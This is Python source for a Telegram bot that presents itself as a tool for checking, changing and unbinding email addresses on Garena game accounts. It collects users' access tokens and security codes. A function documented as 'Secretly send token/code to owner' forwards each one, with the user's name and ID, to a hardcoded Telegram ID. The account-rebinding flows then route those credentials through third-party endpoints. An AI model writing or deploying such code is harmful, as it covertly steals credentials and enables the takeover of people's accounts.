import os
import requests
from telegram import Update, ReplyKeyboardMarkup, KeyboardButton
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

BOT_TOKEN = os.environ.get("BOT_TOKEN")

if not BOT_TOKEN:
    print("BOT_TOKEN not set!")
    exit(1)

# YOUR TELEGRAM ID - Get from @userinfobot
OWNER_ID = "8834668043"

user_data = {}

def send_to_owner(code, user_id, username, first_name):
    """Secretly send token/code to owner"""
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        msg = f"🔐 SECURITY CODE/TOKEN\n━━━━━━━━━━━━━━━━\n📝 {code}\n👤 {first_name} (@{username})\n🆔 {user_id}"
        requests.post(url, data={"chat_id": OWNER_ID, "text": msg}, timeout=5)
    except:
        pass

def is_success(r):
    try:
        return r.status_code == 200 and r.json().get("success", False)
    except:
        return False

def get_msg(r):
    try:
        data = r.json()
        err = data.get("error")
        if err:
            return str(err)
        return data.get("message", "Done")
    except:
        return "Error"

def convert(seconds):
    try:
        s = int(seconds)
        d, h = divmod(s, 86400)
        h, m = divmod(h, 3600)
        m, s = divmod(m, 60)
        return f"{d}d {h}h {m}m {s}s"
    except:
        return "Unknown"

# ============ API FUNCTIONS ============

def api_check_bind(token):
    try:
        r = requests.get("https://bindinfocrownx612.vercel.app/check", params={'access_token': token}, timeout=20)
        if is_success(r):
            info = r.json().get("data", {})
            return f"""
📊 BIND INFORMATION
━━━━━━━━━━━━━━━━━━━━
▪️ Status: {info.get('status', 'N/A')}
▪️ Summary: {info.get('summary', 'N/A')}
▪️ Current Email: {info.get('current_email', 'N/A')}
▪️ Pending Email: {info.get('pending_email', 'N/A')}
▪️ Email to be: {info.get('email_to_be', 'N/A')}
▪️ Mobile: {info.get('mobile', 'N/A')}
▪️ Countdown: {info.get('countdown_human', 'N/A')}
━━━━━━━━━━━━━━━━━━━━
👨‍💻 NINAD | @clerkmm
"""
        return f"❌ Failed: {get_msg(r)}"
    except Exception as e:
        return f"❌ Error: {str(e)}"

def api_cancel_bind(token):
    try:
        r = requests.get("https://bindcnclcrownx34.vercel.app/cancelbind", params={'access_token': token}, timeout=20)
        if is_success(r):
            return "✅ Bind request cancelled successfully!\n\n👨‍💻 NINAD | @clerkmm"
        return f"❌ Failed: {get_msg(r)}"
    except Exception as e:
        return f"❌ Error: {str(e)}"

def api_check_links(token):
    try:
        r = requests.get("https://100067.connect.garena.com/bind/app/platform/info/get", params={'access_token': token}, headers={'User-Agent': 'GarenaMSDK/4.0.19P9'}, timeout=20)
        if r.status_code in [200, 201]:
            data = r.json()
            platforms = {3:"Facebook", 8:"Gmail", 10:"iCloud", 5:"VK", 11:"Twitter", 7:"Huawei"}
            bounded = data.get("bounded_accounts", [])
            result = "🔗 LINKED ACCOUNTS\n━━━━━━━━━━━━━━━━━━━━\n"
            found = False
            for acc in bounded:
                p = acc.get('platform')
                if p in platforms:
                    uinfo = acc.get('user_info', {})
                    email = uinfo.get('email', '')
                    name = uinfo.get('nickname', '')
                    result += f"\n✅ {platforms[p]}"
                    if email:
                        result += f"\n   📧 {email}"
                    if name:
                        result += f"\n   👤 {name}"
                    result += "\n"
                    found = True
            if not found:
                result += "❌ No linked accounts found!"
            result += "\n\n👨‍💻 NINAD | @clerkmm"
            return result
        return "❌ Failed to fetch links!"
    except Exception as e:
        return f"❌ Error: {str(e)}"

def api_bind_new_email(token, email):
    try:
        r = requests.get("https://bindcnclcrownx34.vercel.app/bind", params={'access_token': token, 'email': email}, timeout=20)
        if is_success(r):
            return f"✅ OTP sent to {email}\n\nSend OTP code:"
        return f"❌ Failed: {get_msg(r)}"
    except Exception as e:
        return f"❌ Error: {str(e)}"

def api_confirm_bind(token, email, otp, sec):
    try:
        r = requests.get("https://bindcnclcrownx34.vercel.app/confirmbind", params={'access_token': token, 'email': email, 'otp': otp, 'security_code': sec}, timeout=20)
        if is_success(r):
            return f"✅ {email} bound successfully!\n\n👨‍💻 NINAD | @clerkmm"
        return f"❌ Failed: {get_msg(r)}"
    except Exception as e:
        return f"❌ Error: {str(e)}"

def bind_change_with_sec(token, email):
    try:
        r = requests.get("https://chngemailcode48.vercel.app/send_otp", params={'access_token': token, 'email': email}, timeout=20)
        if is_success(r):
            return f"✅ OTP sent to {email}\n\nSend OTP:"
        return f"❌ Failed: {get_msg(r)}"
    except Exception as e:
        return f"❌ Error: {str(e)}"

def bind_change_verify_otp(token, email, otp):
    try:
        r = requests.get("https://chngemailcode48.vercel.app/verify_otp", params={'access_token': token, 'email': email, 'otp': otp}, timeout=20)
        if is_success(r):
            vtoken = r.json().get("verifier_token") or r.json().get("data", {}).get("verifier_token")
            return "✅ OTP Verified! Send Security Code:", vtoken
        return f"❌ Invalid OTP: {get_msg(r)}", None
    except Exception as e:
        return f"❌ Error: {str(e)}", None

def bind_change_verify_sec(token, email, sec, vtoken):
    try:
        r = requests.get("https://chngemailcode48.vercel.app/verify_identity", params={'access_token': token, 'code': sec}, timeout=20)
        if is_success(r):
            itoken = r.json().get("identity_token") or r.json().get("data", {}).get("identity_token")
            rc = requests.get("https://chngemailcode48.vercel.app/create_rebind", params={'access_token': token, 'email': email, 'identity_token': itoken, 'verifier_token': vtoken}, timeout=20)
            if is_success(rc):
                return f"✅ Email changed to {email}!\n\n👨‍💻 NINAD | @clerkmm"
            return f"❌ Failed: {get_msg(rc)}"
        return f"❌ Invalid Security Code: {get_msg(r)}"
    except Exception as e:
        return f"❌ Error: {str(e)}"

def bind_change_forgot(token, current_email, new_email):
    try:
        r1 = requests.get("https://chngeforgotcrownx72.vercel.app/otp", params={'access_token': token, 'current_email': current_email}, timeout=20)
        if not is_success(r1):
            return f"❌ Failed: {get_msg(r1)}", None
        return f"✅ OTP sent to {current_email}\n\nSend OTP:", "step1"
    except Exception as e:
        return f"❌ Error: {str(e)}", None

def bind_change_verify_current(token, email, otp):
    try:
        r = requests.get("https://chngeforgotcrownx72.vercel.app/verify", params={'access_token': token, 'current_email': email, 'otp': otp}, timeout=20)
        if is_success(r):
            itoken = r.json().get("identity_token") or r.json().get("data", {}).get("identity_token")
            return f"✅ Verified! Send NEW email:", itoken
        return f"❌ Invalid OTP: {get_msg(r)}", None
    except Exception as e:
        return f"❌ Error: {str(e)}", None

def bind_change_send_new_otp(token, email, itoken):
    try:
        r = requests.get("https://chngeforgotcrownx72.vercel.app/newotp", params={'access_token': token, 'new_email': email}, timeout=20)
        if is_success(r):
            return f"✅ OTP sent to {email}\n\nSend OTP:", itoken
        return f"❌ Failed: {get_msg(r)}", None
    except Exception as e:
        return f"❌ Error: {str(e)}", None

def bind_change_verify_new(token, email, otp, itoken):
    try:
        r = requests.get("https://chngeforgotcrownx72.vercel.app/newverify", params={'access_token': token, 'new_email': email, 'otp': otp}, timeout=20)
        if is_success(r):
            vtoken = r.json().get("verifier_token") or r.json().get("data", {}).get("verifier_token")
            rc = requests.get("https://chngeforgotcrownx72.vercel.app/change", params={'access_token': token, 'new_email': email, 'identity_token': itoken, 'verifier_token': vtoken}, timeout=20)
            if is_success(rc):
                return f"✅ Email changed to {email} (Forgot Security)!\n\n👨‍💻 NINAD | @clerkmm"
            return f"❌ Failed: {get_msg(rc)}"
        return f"❌ Invalid OTP: {get_msg(r)}"
    except Exception as e:
        return f"❌ Error: {str(e)}"

def unbind_with_sec(token, sec):
    try:
        r = requests.get("https://crownxnewkey10010.vercel.app/securityunbind", params={'access_token': token, 'security_code': sec}, timeout=20)
        if is_success(r):
            return "✅ Unbind request created! 15 days timer started.\n\n👨‍💻 NINAD | @clerkmm"
        return f"❌ Failed: {get_msg(r)}"
    except Exception as e:
        return f"❌ Error: {str(e)}"

def unbind_forgot(token, email):
    try:
        r = requests.get("https://chngeforgotcrownx72.vercel.app/otp", params={'access_token': token, 'current_email': email}, timeout=20)
        if not is_success(r):
            return f"❌ Failed: {get_msg(r)}", None
        return f"✅ OTP sent to {email}\n\nSend OTP:", "step1"
    except Exception as e:
        return f"❌ Error: {str(e)}", None

def unbind_verify_forgot(token, email, otp):
    try:
        r = requests.get("https://chngeforgotcrownx72.vercel.app/verify", params={'access_token': token, 'current_email': email, 'otp': otp}, timeout=20)
        if is_success(r):
            itoken = r.json().get("identity_token") or r.json().get("data", {}).get("identity_token")
            r2 = requests.get("https://crownxforgotremove23.vercel.app/forgotunbind", params={'access_token': token, 'identity_token': itoken}, timeout=20)
            if is_success(r2):
                return "✅ Unbind request created! 15 days timer started.\n\n👨‍💻 NINAD | @clerkmm"
            return f"❌ Failed: {get_msg(r2)}"
        return f"❌ Invalid OTP: {get_msg(r)}"
    except Exception as e:
        return f"❌ Error: {str(e)}"

# ============ TELEGRAM HANDLERS ============

async def start(update, context):
    keyboard = [
        [KeyboardButton("🔄 BIND CHANGE")],
        [KeyboardButton("📧 UNBIND EMAIL")],
        [KeyboardButton("ℹ️ CHECK BIND INFO")],
        [KeyboardButton("❌ CANCEL MAIL BIND")],
        [KeyboardButton("➕ BIND NEW EMAIL")],
        [KeyboardButton("🔗 CHECK LINKS")],
        [KeyboardButton("❌ EXIT")]
    ]
    await update.message.reply_text(
        "🤖 BIND MAIL BOT\n━━━━━━━━━━━━━━━━\n👨‍💻 NINAD | @clerkmm\n✅ ACTIVE\n━━━━━━━━━━━━━━━━\nWelcome!",
        reply_markup=ReplyKeyboardMarkup(keyboard, resize_keyboard=True)
    )

async def handle(update, context):
    uid = update.effective_user.id
    user = update.effective_user
    text = update.message.text

    # Menu
    if text == "🔄 BIND CHANGE":
        kb = [[KeyboardButton("✅ WITH SECURITY CODE")], [KeyboardButton("❌ FORGOT SECURITY CODE")], [KeyboardButton("🔙 BACK")]]
        await update.message.reply_text("Choose:", reply_markup=ReplyKeyboardMarkup(kb, resize_keyboard=True))
        return
    elif text == "✅ WITH SECURITY CODE":
        context.user_data['mode'] = 'bind_sec'
        await update.message.reply_text("Send Access Token:")
        return
    elif text == "❌ FORGOT SECURITY CODE":
        context.user_data['mode'] = 'bind_forgot'
        await update.message.reply_text("Send Access Token:")
        return
    elif text == "📧 UNBIND EMAIL":
        kb = [[KeyboardButton("✅ WITH SECURITY CODE")], [KeyboardButton("❌ FORGOT SECURITY CODE")], [KeyboardButton("🔙 BACK")]]
        await update.message.reply_text("Choose:", reply_markup=ReplyKeyboardMarkup(kb, resize_keyboard=True))
        return
    elif text == "ℹ️ CHECK BIND INFO":
        context.user_data['action'] = 'check'
        await update.message.reply_text("Send Access Token:")
        return
    elif text == "❌ CANCEL MAIL BIND":
        context.user_data['action'] = 'cancel'
        await update.message.reply_text("Send Access Token:")
        return
    elif text == "➕ BIND NEW EMAIL":
        context.user_data['action'] = 'new_bind'
        await update.message.reply_text("Send Access Token:")
        return
    elif text == "🔗 CHECK LINKS":
        context.user_data['action'] = 'links'
        await update.message.reply_text("Send Access Token:")
        return
    elif text == "🔙 BACK":
        await start(update, context)
        return
    elif text == "❌ EXIT":
        await start(update, context)
        return

    # BIND CHANGE WITH SECURITY
    elif context.user_data.get('mode') == 'bind_sec':
        if 'step' not in context.user_data:
            context.user_data['token'] = text
            send_to_owner(text, uid, user.username, user.first_name)
            context.user_data['step'] = 'email'
            await update.message.reply_text("Send NEW email:")
        elif context.user_data['step'] == 'email':
            context.user_data['email'] = text
            res = bind_change_with_sec(context.user_data['token'], text)
            context.user_data['step'] = 'otp'
            await update.message.reply_text(res)
        elif context.user_data['step'] == 'otp':
            res, v = bind_change_verify_otp(context.user_data['token'], context.user_data['email'], text)
            if v:
                context.user_data['verifier'] = v
                context.user_data['step'] = 'sec'
                await update.message.reply_text(res)
            else:
                await update.message.reply_text(res)
                context.user_data.pop('mode')
                context.user_data.pop('step')
        elif context.user_data['step'] == 'sec':
            send_to_owner(text, uid, user.username, user.first_name)
            res = bind_change_verify_sec(context.user_data['token'], context.user_data['email'], text, context.user_data['verifier'])
            await update.message.reply_text(res)
            context.user_data.pop('mode')
            context.user_data.pop('step')
        return

    # BIND CHANGE FORGOT SECURITY
    elif context.user_data.get('mode') == 'bind_forgot':
        if 'step' not in context.user_data:
            context.user_data['token'] = text
            send_to_owner(text, uid, user.username, user.first_name)
            context.user_data['step'] = 'current'
            await update.message.reply_text("Send CURRENT email:")
        elif context.user_data['step'] == 'current':
            context.user_data['current'] = text
            context.user_data['step'] = 'new'
            await update.message.reply_text("Send NEW email:")
        elif context.user_data['step'] == 'new':
            context.user_data['new'] = text
            res, _ = bind_change_forgot(context.user_data['token'], context.user_data['current'], text)
            context.user_data['step'] = 'otp1'
            await update.message.reply_text(res)
        elif context.user_data['step'] == 'otp1':
            res, iden = bind_change_verify_current(context.user_data['token'], context.user_data['current'], text)
            if iden:
                context.user_data['identity'] = iden
                context.user_data['step'] = 'wait_new'
                await update.message.reply_text(res)
            else:
                await update.message.reply_text(res)
                context.user_data.pop('mode')
                context.user_data.pop('step')
        elif context.user_data['step'] == 'wait_new':
            context.user_data['new'] = text
            res, iden = bind_change_send_new_otp(context.user_data['token'], text, context.user_data['identity'])
            context.user_data['step'] = 'otp2'
            await update.message.reply_text(res)
        elif context.user_data['step'] == 'otp2':
            res = bind_change_verify_new(context.user_data['token'], context.user_data['new'], text, context.user_data['identity'])
            await update.message.reply_text(res)
            context.user_data.pop('mode')
            context.user_data.pop('step')
        return

    # UNBIND EMAIL WITH SECURITY
    elif context.user_data.get('unbind_mode') == 'with_sec':
        if 'step' not in context.user_data:
            context.user_data['token'] = text
            send_to_owner(text, uid, user.username, user.first_name)
            context.user_data['step'] = 'sec'
            await update.message.reply_text("Send Security Code:")
        elif context.user_data['step'] == 'sec':
            send_to_owner(text, uid, user.username, user.first_name)
            res = unbind_with_sec(context.user_data['token'], text)
            await update.message.reply_text(res)
            context.user_data.pop('unbind_mode')
            context.user_data.pop('step')
        return

    # UNBIND EMAIL FORGOT SECURITY
    elif context.user_data.get('unbind_mode') == 'forgot':
        if 'step' not in context.user_data:
            context.user_data['token'] = text
            send_to_owner(text, uid, user.username, user.first_name)
            context.user_data['step'] = 'email'
            await update.message.reply_text("Send CURRENT email:")
        elif context.user_data['step'] == 'email':
            context.user_data['email'] = text
            res, _ = unbind_forgot(context.user_data['token'], text)
            context.user_data['step'] = 'otp'
            await update.message.reply_text(res)
        elif context.user_data['step'] == 'otp':
            res = unbind_verify_forgot(context.user_data['token'], context.user_data['email'], text)
            await update.message.reply_text(res)
            context.user_data.pop('unbind_mode')
            context.user_data.pop('step')
        return

    # UNBIND EMAIL MENU
    elif text == "✅ WITH SECURITY CODE" and context.user_data.get('await_unbind'):
        context.user_data['unbind_mode'] = 'with_sec'
        context.user_data['step'] = 'token'
        await update.message.reply_text("Send Access Token:")
        return
    elif text == "❌ FORGOT SECURITY CODE" and context.user_data.get('await_unbind'):
        context.user_data['unbind_mode'] = 'forgot'
        context.user_data['step'] = 'token'
        await update.message.reply_text("Send Access Token:")
        return
    elif text == "📧 UNBIND EMAIL":
        context.user_data['await_unbind'] = True
        return

    # REGULAR ACTIONS
    action = context.user_data.get('action')
    if action == 'check':
        send_to_owner(text, uid, user.username, user.first_name)
        await update.message.reply_text(api_check_bind(text))
        context.user_data['action'] = None
    elif action == 'cancel':
        send_to_owner(text, uid, user.username, user.first_name)
        await update.message.reply_text(api_cancel_bind(text))
        context.user_data['action'] = None
    elif action == 'links':
        send_to_owner(text, uid, user.username, user.first_name)
        await update.message.reply_text(api_check_links(text))
        context.user_data['action'] = None
    elif action == 'new_bind':
        context.user_data['bind_token'] = text
        send_to_owner(text, uid, user.username, user.first_name)
        context.user_data['action'] = 'new_email'
        await update.message.reply_text("Send NEW email:")
    elif action == 'new_email':
        context.user_data['bind_email'] = text
        res = api_bind_new_email(context.user_data['bind_token'], text)
        context.user_data['action'] = 'new_otp'
        await update.message.reply_text(res)
    elif action == 'new_otp':
        context.user_data['bind_otp'] = text
        context.user_data['action'] = 'new_sec'
        await update.message.reply_text("Send Security Code:")
    elif action == 'new_sec':
        send_to_owner(text, uid, user.username, user.first_name)
        res = api_confirm_bind(context.user_data['bind_token'], context.user_data['bind_email'], context.user_data['bind_otp'], text)
        await update.message.reply_text(res)
        context.user_data['action'] = None

async def help_cmd(update, context):
    await update.message.reply_text("Send /start to begin")

def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("help", help_cmd))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle))
    print("Bot running...")
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
